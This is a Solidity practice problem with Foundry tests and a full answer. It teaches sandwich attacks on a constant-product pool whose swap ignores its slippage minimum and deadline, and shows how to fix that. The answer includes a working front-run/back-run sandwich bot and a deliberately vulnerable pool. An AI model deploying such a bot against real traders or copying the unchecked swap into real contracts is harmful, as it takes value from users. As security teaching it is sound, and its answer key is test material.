# Problem 1308: Sandwich a Swap With No Slippage Limit, Then Fix the Pool

- **Difficulty:** Medium
- **Topics:** sandwich attack, MEV, slippage limit (`minAmountOut`), swap deadline, constant-product AMM, custom errors, exploit and fix tests in Foundry
- **Source:** Original · [ethereum.org: Maximal extractable value (MEV)](https://ethereum.org/en/developers/docs/mev/), [SWC-114: Transaction Order Dependence](https://swcregistry.io/docs/SWC-114), [Foundry: warp](https://getfoundry.sh/reference/cheatcodes/warp)

## Real-world context

**From job descriptions:** a security audit track at CertiK asks for people "Familiar with classic attack vectors and vulnerabilities such as reentrancy, sandwich attacks, overflow/underflow" ([CertiK: Blockchain Security Expert, Security Audit Track](https://jobs.lever.co/certik/d3b215da-1367-4a98-9fcf-4a63249125da)).

A swap that accepts any output at any time is the textbook sandwich victim: a bot places one trade
before the victim's transaction and one after it, and keeps the price difference. Audits of routers,
vaults and aggregators check that every swap enforces a minimum output and a deadline, and that those
arguments are not accepted and then ignored.

## Problem

`PoolVulnerable1308` (given) is a constant-product pool for two tokens, `tokenX` (WETH) and `tokenY`
(USDC). A swap of `amountIn` against reserves `reserveIn` and `reserveOut` pays

```text
amountOut = amountIn * 997 * reserveOut / (reserveIn * 1000 + amountIn * 997)      (rounded down)
```

that is, a 0.3% fee on the input. `swap(tokenIn, amountIn, minAmountOut, deadline)` pulls `amountIn`
from the caller and sends `amountOut` to the caller. The front end sends a `minAmountOut` and a
`deadline`, but the contract never reads them:

```text
function swap(address tokenIn, uint256 amountIn, uint256, uint256) external returns (uint256 amountOut)
                                                  // minAmountOut ^   ^ deadline: accepted and ignored
```

**Part 1, exploit.** Write the two functions of `SandwichBot1308`. The bot holds `tokenX` and swaps
with no limits of its own (`minAmountOut` 0, `deadline` `type(uint256).max`):

- `frontRun(amountIn)`: approve the pool and swap `amountIn` of `tokenX` for `tokenY`;
- `backRun()`: approve the pool and swap the bot's whole `tokenY` balance back into `tokenX`.

The test pool holds 1,000 WETH and 3,000,000 USDC. A victim sells 100 WETH and asks for at least 99%
of the quote. The bot front-runs with 200 WETH, the victim's transaction executes, the bot back-runs.

**Part 2, fix.** `Pool1308` starts as a copy of the vulnerable pool. Make `swap` enforce its limits,
in this order, before any token moves:

1. revert with `Expired(deadline, block.timestamp)` when `block.timestamp > deadline` (a swap at
   exactly `deadline` is still valid);
2. an unknown `tokenIn` reverts with `UnknownToken(tokenIn)` (given, through `quote`);
3. revert with `InsufficientOutput(amountOut, minAmountOut)` when the computed output is below
   `minAmountOut`.

The tokens, the reserves, `seed`, `quote`, the transfers and the errors are given.

## Examples

```text
pool 1,000 WETH / 3,000,000 USDC, victim sells 100 WETH, quote 271,983.27 USDC, minimum 99% of it
bot front-runs with 200 WETH, victim swaps, bot back-runs:
  PoolVulnerable1308: the victim receives 191,870.96 USDC (29.5% below the quote, the minimum is
                      ignored) and the bot's 300 WETH become 330.32 WETH
  Pool1308:           the victim's swap reverts InsufficientOutput(191870.96e18, 269263.43e18);
                      the bot backs out and ends with 299.0005 WETH, a loss
bot front-runs with only 5 WETH on Pool1308: the victim is within its limit (269,409.24 USDC,
  0.946% below the quote) and the bot still ends with 1.0039 WETH more
swap(tokenX, 10 ether, quote + 1, deadline)  -> revert InsufficientOutput(quote, quote + 1)
swap(tokenX, 10 ether, 0, now - 1)           -> revert Expired(now - 1, now)
```

## Constraints

- Amounts and reserves in the tests stay below 2^100, so the swap formula never overflows.
- Both tokens use 18 decimals.

## Hints

1. The victim's price is decided by the reserves at the moment its transaction executes, not at the
   moment it was signed. Which arguments of `swap` let the victim say what it accepts?
2. Every check runs before any token moves, so a revert leaves the pool and the caller untouched.
3. A slippage limit does not make sandwiches impossible; it caps how much one victim can lose. The
   tests show both effects.

## Starter code

Write your code in [`solidity/src/practice/p1308_missing_slippage_sandwich.sol`](../solidity/src/practice/p1308_missing_slippage_sandwich.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1308_missing_slippage_sandwich.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

/// Given: a mock token with an open `mint`.
contract Token1308 is ERC20 {
    constructor(string memory name_, string memory symbol_) ERC20(name_, symbol_) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IPool1308 {
    error Expired(uint256 deadline, uint256 timestamp);
    error InsufficientOutput(uint256 amountOut, uint256 minAmountOut);
    error UnknownToken(address token);

    function tokenX() external view returns (IERC20);
    function tokenY() external view returns (IERC20);
    function reserveX() external view returns (uint256);
    function reserveY() external view returns (uint256);
    function seed(uint256 amountX, uint256 amountY) external;
    function quote(address tokenIn, uint256 amountIn) external view returns (uint256 amountOut);
    function swap(address tokenIn, uint256 amountIn, uint256 minAmountOut, uint256 deadline)
        external
        returns (uint256 amountOut);
}

/// Given: the vulnerable pool. `swap` accepts a minimum and a deadline and never looks at them.
contract PoolVulnerable1308 is IPool1308 {
    using SafeERC20 for IERC20;

    IERC20 public immutable tokenX;
    IERC20 public immutable tokenY;
    uint256 public reserveX;
    uint256 public reserveY;

    constructor(IERC20 tokenX_, IERC20 tokenY_) {
        tokenX = tokenX_;
        tokenY = tokenY_;
    }

    function seed(uint256 amountX, uint256 amountY) external {
        tokenX.safeTransferFrom(msg.sender, address(this), amountX);
        tokenY.safeTransferFrom(msg.sender, address(this), amountY);
        reserveX += amountX;
        reserveY += amountY;
    }

    function quote(address tokenIn, uint256 amountIn) public view returns (uint256 amountOut) {
        (uint256 reserveIn, uint256 reserveOut) = _reservesFor(tokenIn);
        uint256 amountInWithFee = amountIn * 997;
        return amountInWithFee * reserveOut / (reserveIn * 1000 + amountInWithFee);
    }

    function swap(address tokenIn, uint256 amountIn, uint256, uint256) external returns (uint256 amountOut) {
        amountOut = quote(tokenIn, amountIn);
        if (tokenIn == address(tokenX)) {
            reserveX += amountIn;
            reserveY -= amountOut;
            tokenX.safeTransferFrom(msg.sender, address(this), amountIn);
            tokenY.safeTransfer(msg.sender, amountOut);
        } else {
            reserveY += amountIn;
            reserveX -= amountOut;
            tokenY.safeTransferFrom(msg.sender, address(this), amountIn);
            tokenX.safeTransfer(msg.sender, amountOut);
        }
    }

    function _reservesFor(address tokenIn) internal view returns (uint256 reserveIn, uint256 reserveOut) {
        if (tokenIn == address(tokenX)) return (reserveX, reserveY);
        if (tokenIn == address(tokenY)) return (reserveY, reserveX);
        revert UnknownToken(tokenIn);
    }
}

/// The pool under test: FIX IT. It starts out identical to `PoolVulnerable1308`.
contract Pool1308 is IPool1308 {
    using SafeERC20 for IERC20;

    IERC20 public immutable tokenX;
    IERC20 public immutable tokenY;
    uint256 public reserveX;
    uint256 public reserveY;

    constructor(IERC20 tokenX_, IERC20 tokenY_) {
        tokenX = tokenX_;
        tokenY = tokenY_;
    }

    function seed(uint256 amountX, uint256 amountY) external {
        tokenX.safeTransferFrom(msg.sender, address(this), amountX);
        tokenY.safeTransferFrom(msg.sender, address(this), amountY);
        reserveX += amountX;
        reserveY += amountY;
    }

    function quote(address tokenIn, uint256 amountIn) public view returns (uint256 amountOut) {
        (uint256 reserveIn, uint256 reserveOut) = _reservesFor(tokenIn);
        uint256 amountInWithFee = amountIn * 997;
        return amountInWithFee * reserveOut / (reserveIn * 1000 + amountInWithFee);
    }

    function swap(address tokenIn, uint256 amountIn, uint256, uint256) external returns (uint256 amountOut) {
        amountOut = quote(tokenIn, amountIn);
        if (tokenIn == address(tokenX)) {
            reserveX += amountIn;
            reserveY -= amountOut;
            tokenX.safeTransferFrom(msg.sender, address(this), amountIn);
            tokenY.safeTransfer(msg.sender, amountOut);
        } else {
            reserveY += amountIn;
            reserveX -= amountOut;
            tokenY.safeTransferFrom(msg.sender, address(this), amountIn);
            tokenX.safeTransfer(msg.sender, amountOut);
        }
    }

    function _reservesFor(address tokenIn) internal view returns (uint256 reserveIn, uint256 reserveOut) {
        if (tokenIn == address(tokenX)) return (reserveX, reserveY);
        if (tokenIn == address(tokenY)) return (reserveY, reserveX);
        revert UnknownToken(tokenIn);
    }
}

/// Part 1: a sandwich bot. It holds `tokenX`; the test calls `frontRun`, lets the victim trade, then calls `backRun`.
contract SandwichBot1308 {
    IPool1308 public immutable pool;

    constructor(IPool1308 pool_) {
        pool = pool_;
    }

    function frontRun(uint256 amountIn) external {
        revert("Write your solution here");
    }

    function backRun() external {
        revert("Write your solution here");
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract SandwichSlippageTest1308 is Test {
    Token1308 internal weth;
    Token1308 internal usdc;
    IPool1308 internal vulnerable;
    IPool1308 internal pool;
    address internal victim = makeAddr("victim");
    address internal trader = makeAddr("trader");

    function setUp() public {
        weth = new Token1308("Wrapped Ether", "WETH");
        usdc = new Token1308("USD Coin", "USDC");
        vulnerable = new PoolVulnerable1308(weth, usdc);
        pool = new Pool1308(weth, usdc);
        _seed(vulnerable);
        _seed(pool);
    }

    /// 1,000 WETH against 3,000,000 USDC.
    function _seed(IPool1308 target) internal {
        weth.mint(address(this), 1_000 ether);
        usdc.mint(address(this), 3_000_000 ether);
        weth.approve(address(target), type(uint256).max);
        usdc.approve(address(target), type(uint256).max);
        target.seed(1_000 ether, 3_000_000 ether);
    }

    function _bot(IPool1308 target) internal returns (SandwichBot1308 bot) {
        bot = new SandwichBot1308(target);
        weth.mint(address(bot), 300 ether);
    }

    /// The victim sells 100 WETH.
    function _fundVictim(IPool1308 target) internal {
        weth.mint(victim, 100 ether);
        vm.prank(victim);
        weth.approve(address(target), type(uint256).max);
    }

    function _victimLimit(IPool1308 target) internal view returns (uint256 quoted, uint256 minOut) {
        quoted = target.quote(address(weth), 100 ether);
        minOut = quoted * 99 / 100;
    }

    function test_the_sandwich_beats_the_victim_on_the_vulnerable_pool_whatever_minimum_it_sent() public {
        SandwichBot1308 bot = _bot(vulnerable);
        _fundVictim(vulnerable);
        (uint256 quoted, uint256 minOut) = _victimLimit(vulnerable);
        assertEq(quoted, 271_983_268164044739474402);
        assertEq(minOut, 269_263_435482404292079657);

        bot.frontRun(200 ether);
        vm.prank(victim);
        uint256 received = vulnerable.swap(address(weth), 100 ether, minOut, block.timestamp + 20 minutes);
        bot.backRun();

        assertEq(received, 191_870_960486013569222096);
        assertLt(received, minOut, "the pool ignored the minimum");
        assertEq(usdc.balanceOf(victim), received);
        assertEq(weth.balanceOf(address(bot)), 330_321924020611214718);
        assertEq(usdc.balanceOf(address(bot)), 0);
    }

    function test_the_same_sandwich_makes_the_victim_swap_revert_on_the_fixed_pool() public {
        SandwichBot1308 bot = _bot(pool);
        _fundVictim(pool);
        (, uint256 minOut) = _victimLimit(pool);

        bot.frontRun(200 ether);
        vm.expectRevert(
            abi.encodeWithSelector(IPool1308.InsufficientOutput.selector, 191_870_960486013569222096, minOut)
        );
        vm.prank(victim);
        pool.swap(address(weth), 100 ether, minOut, block.timestamp + 20 minutes);
        bot.backRun();

        assertEq(weth.balanceOf(victim), 100 ether, "the victim keeps its WETH");
        assertEq(usdc.balanceOf(victim), 0);
        assertEq(weth.balanceOf(address(bot)), 299_000502001248246374, "the bot lost 0.9995 WETH to fees");
    }

    function test_a_tolerance_caps_the_loss_but_a_small_sandwich_still_pays() public {
        SandwichBot1308 bot = _bot(pool);
        _fundVictim(pool);
        (uint256 quoted, uint256 minOut) = _victimLimit(pool);

        bot.frontRun(5 ether);
        vm.prank(victim);
        uint256 received = pool.swap(address(weth), 100 ether, minOut, block.timestamp + 20 minutes);
        bot.backRun();

        assertEq(received, 269_409_235388851894208970);
        assertGe(received, minOut);
        assertEq(quoted - received, 2_574_032775192845265432, "the victim lost 0.946% of the quote");
        assertEq(weth.balanceOf(address(bot)) - 300 ether, 1_003918071764331178, "the bot still gains 1.0039 WETH");
    }

    function test_the_pool_enforces_the_minimum_output_exactly() public {
        weth.mint(trader, 10 ether);
        vm.prank(trader);
        weth.approve(address(pool), type(uint256).max);
        uint256 expected = pool.quote(address(weth), 10 ether);
        assertEq(expected, 29_614_741031911838965513);

        vm.prank(trader);
        vm.expectRevert(abi.encodeWithSelector(IPool1308.InsufficientOutput.selector, expected, expected + 1));
        pool.swap(address(weth), 10 ether, expected + 1, block.timestamp);
        assertEq(weth.balanceOf(trader), 10 ether, "nothing moved");
        assertEq(pool.reserveX(), 1_000 ether);

        vm.prank(trader);
        uint256 received = pool.swap(address(weth), 10 ether, expected, block.timestamp);
        assertEq(received, expected);
        assertEq(usdc.balanceOf(trader), expected);
        assertEq(pool.reserveX(), 1_010 ether);
        assertEq(pool.reserveY(), 3_000_000 ether - expected);
        assertGe(pool.reserveX() * pool.reserveY(), 1_000 ether * 3_000_000 ether, "the fee keeps k from shrinking");
    }

    function test_the_pool_enforces_the_deadline_and_checks_it_first() public {
        weth.mint(trader, 10 ether);
        vm.prank(trader);
        weth.approve(address(pool), type(uint256).max);
        vm.warp(1_700_000_000);
        uint256 deadline = block.timestamp + 20 minutes;

        vm.warp(deadline);
        vm.prank(trader);
        pool.swap(address(weth), 1 ether, 0, deadline);

        vm.warp(deadline + 1);
        vm.prank(trader);
        vm.expectRevert(abi.encodeWithSelector(IPool1308.Expired.selector, deadline, deadline + 1));
        pool.swap(address(weth), 1 ether, 0, deadline);

        // an expired swap that also asks for too much reports the deadline first
        vm.prank(trader);
        vm.expectRevert(abi.encodeWithSelector(IPool1308.Expired.selector, deadline, deadline + 1));
        pool.swap(address(weth), 1 ether, type(uint256).max, deadline);
        assertEq(weth.balanceOf(trader), 9 ether);

        // an unknown token is still rejected
        vm.prank(trader);
        vm.expectRevert(abi.encodeWithSelector(IPool1308.UnknownToken.selector, trader));
        pool.swap(trader, 1 ether, 0, deadline + 1);
    }

    function test_a_stale_transaction_executes_on_the_vulnerable_pool_but_not_on_the_fixed_one() public {
        _fundVictim(vulnerable);
        weth.mint(trader, 50 ether);
        vm.prank(trader);
        weth.approve(address(pool), type(uint256).max);
        vm.warp(1_700_000_000);
        uint256 deadline = block.timestamp + 20 minutes;
        vm.warp(block.timestamp + 6 hours);

        vm.prank(victim);
        vulnerable.swap(address(weth), 50 ether, 0, deadline);
        assertEq(
            usdc.balanceOf(victim), 142_448_921274467781111587, "the vulnerable pool executed a six-hour-old order"
        );

        vm.prank(trader);
        vm.expectRevert(abi.encodeWithSelector(IPool1308.Expired.selector, deadline, block.timestamp));
        pool.swap(address(weth), 50 ether, 0, deadline);
        assertEq(usdc.balanceOf(trader), 0);
        assertEq(weth.balanceOf(trader), 50 ether);
    }

    function testFuzz_a_swap_succeeds_exactly_when_the_output_meets_the_minimum(uint96 amountIn, uint96 minOut) public {
        amountIn = uint96(bound(amountIn, 1, 200 ether));
        weth.mint(trader, amountIn);
        vm.prank(trader);
        weth.approve(address(pool), type(uint256).max);
        uint256 expected = pool.quote(address(weth), amountIn);

        vm.prank(trader);
        if (minOut > expected) {
            vm.expectRevert(abi.encodeWithSelector(IPool1308.InsufficientOutput.selector, expected, uint256(minOut)));
            pool.swap(address(weth), amountIn, minOut, block.timestamp);
            assertEq(usdc.balanceOf(trader), 0);
        } else {
            assertEq(pool.swap(address(weth), amountIn, minOut, block.timestamp), expected);
            assertEq(usdc.balanceOf(trader), expected);
        }
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the pool prices every swap at its reserves when the transaction runs, so whoever orders
transactions can move the reserves first. The bot sells 200 WETH ahead of the victim, which makes
USDC more expensive for the victim; after the victim's 100 WETH the pool holds extra WETH, and the
bot buys it back cheaply. The profit is the victim's loss minus fees. The fix gives the victim a way
to say no: the minimum output turns an unacceptable price into a revert, and the deadline stops a
transaction that waited in the mempool from executing at a price chosen hours later. A limit does
not remove the attack: a small sandwich inside the victim's tolerance still pays, but its profit
is bounded by the tolerance.

**Solidity concepts:**

- Constant-product pricing: the price moves with the reserves, so a trade before yours changes
  your result; the order of transactions in a block is not under the user's control
  ([MEV](https://ethereum.org/en/developers/docs/mev/)).
- Custom errors with arguments make the revert reason testable
  ([errors](https://docs.soliditylang.org/en/latest/contracts.html#errors)).
- `block.timestamp` is the timestamp of the block that includes the transaction, which is what a
  deadline is compared with
  ([block properties](https://docs.soliditylang.org/en/latest/units-and-global-variables.html#block-and-transaction-properties)).
- Unnamed function parameters are allowed and silence the unused-parameter warning, which is also how
  an ignored argument looks in an audit.
- Foundry: `vm.warp(timestamp)` sets `block.timestamp`
  ([warp](https://getfoundry.sh/reference/cheatcodes/warp)).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

/// Given: a mock token with an open `mint`.
contract Token1308 is ERC20 {
    constructor(string memory name_, string memory symbol_) ERC20(name_, symbol_) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IPool1308 {
    error Expired(uint256 deadline, uint256 timestamp);
    error InsufficientOutput(uint256 amountOut, uint256 minAmountOut);
    error UnknownToken(address token);

    function tokenX() external view returns (IERC20);
    function tokenY() external view returns (IERC20);
    function reserveX() external view returns (uint256);
    function reserveY() external view returns (uint256);
    function seed(uint256 amountX, uint256 amountY) external;
    function quote(address tokenIn, uint256 amountIn) external view returns (uint256 amountOut);
    function swap(address tokenIn, uint256 amountIn, uint256 minAmountOut, uint256 deadline)
        external
        returns (uint256 amountOut);
}

/// Given: the vulnerable pool. `swap` accepts a minimum and a deadline and never looks at them.
contract PoolVulnerable1308 is IPool1308 {
    using SafeERC20 for IERC20;

    IERC20 public immutable tokenX;
    IERC20 public immutable tokenY;
    uint256 public reserveX;
    uint256 public reserveY;

    constructor(IERC20 tokenX_, IERC20 tokenY_) {
        tokenX = tokenX_;
        tokenY = tokenY_;
    }

    function seed(uint256 amountX, uint256 amountY) external {
        tokenX.safeTransferFrom(msg.sender, address(this), amountX);
        tokenY.safeTransferFrom(msg.sender, address(this), amountY);
        reserveX += amountX;
        reserveY += amountY;
    }

    function quote(address tokenIn, uint256 amountIn) public view returns (uint256 amountOut) {
        (uint256 reserveIn, uint256 reserveOut) = _reservesFor(tokenIn);
        uint256 amountInWithFee = amountIn * 997;
        return amountInWithFee * reserveOut / (reserveIn * 1000 + amountInWithFee);
    }

    function swap(address tokenIn, uint256 amountIn, uint256, uint256) external returns (uint256 amountOut) {
        amountOut = quote(tokenIn, amountIn);
        if (tokenIn == address(tokenX)) {
            reserveX += amountIn;
            reserveY -= amountOut;
            tokenX.safeTransferFrom(msg.sender, address(this), amountIn);
            tokenY.safeTransfer(msg.sender, amountOut);
        } else {
            reserveY += amountIn;
            reserveX -= amountOut;
            tokenY.safeTransferFrom(msg.sender, address(this), amountIn);
            tokenX.safeTransfer(msg.sender, amountOut);
        }
    }

    function _reservesFor(address tokenIn) internal view returns (uint256 reserveIn, uint256 reserveOut) {
        if (tokenIn == address(tokenX)) return (reserveX, reserveY);
        if (tokenIn == address(tokenY)) return (reserveY, reserveX);
        revert UnknownToken(tokenIn);
    }
}

/// The pool under test: FIX IT. It starts out identical to `PoolVulnerable1308`.
contract Pool1308 is IPool1308 {
    using SafeERC20 for IERC20;

    IERC20 public immutable tokenX;
    IERC20 public immutable tokenY;
    uint256 public reserveX;
    uint256 public reserveY;

    constructor(IERC20 tokenX_, IERC20 tokenY_) {
        tokenX = tokenX_;
        tokenY = tokenY_;
    }

    function seed(uint256 amountX, uint256 amountY) external {
        tokenX.safeTransferFrom(msg.sender, address(this), amountX);
        tokenY.safeTransferFrom(msg.sender, address(this), amountY);
        reserveX += amountX;
        reserveY += amountY;
    }

    function quote(address tokenIn, uint256 amountIn) public view returns (uint256 amountOut) {
        (uint256 reserveIn, uint256 reserveOut) = _reservesFor(tokenIn);
        uint256 amountInWithFee = amountIn * 997;
        return amountInWithFee * reserveOut / (reserveIn * 1000 + amountInWithFee);
    }

    function swap(address tokenIn, uint256 amountIn, uint256 minAmountOut, uint256 deadline)
        external
        returns (uint256 amountOut)
    {
        if (block.timestamp > deadline) revert Expired(deadline, block.timestamp);
        amountOut = quote(tokenIn, amountIn);
        if (amountOut < minAmountOut) revert InsufficientOutput(amountOut, minAmountOut);
        if (tokenIn == address(tokenX)) {
            reserveX += amountIn;
            reserveY -= amountOut;
            tokenX.safeTransferFrom(msg.sender, address(this), amountIn);
            tokenY.safeTransfer(msg.sender, amountOut);
        } else {
            reserveY += amountIn;
            reserveX -= amountOut;
            tokenY.safeTransferFrom(msg.sender, address(this), amountIn);
            tokenX.safeTransfer(msg.sender, amountOut);
        }
    }

    function _reservesFor(address tokenIn) internal view returns (uint256 reserveIn, uint256 reserveOut) {
        if (tokenIn == address(tokenX)) return (reserveX, reserveY);
        if (tokenIn == address(tokenY)) return (reserveY, reserveX);
        revert UnknownToken(tokenIn);
    }
}

/// Part 1: a sandwich bot. It holds `tokenX`; the test calls `frontRun`, lets the victim trade, then calls `backRun`.
contract SandwichBot1308 {
    IPool1308 public immutable pool;

    constructor(IPool1308 pool_) {
        pool = pool_;
    }

    function frontRun(uint256 amountIn) external {
        IERC20 tokenX = pool.tokenX();
        tokenX.approve(address(pool), amountIn);
        pool.swap(address(tokenX), amountIn, 0, type(uint256).max);
    }

    function backRun() external {
        IERC20 tokenY = pool.tokenY();
        uint256 held = tokenY.balanceOf(address(this));
        tokenY.approve(address(pool), held);
        pool.swap(address(tokenY), held, 0, type(uint256).max);
    }
}
```

Full tested solution: [`solidity/src/solutions/p1308_missing_slippage_sandwich.sol`](../solidity/src/solutions/p1308_missing_slippage_sandwich.sol)

</details>
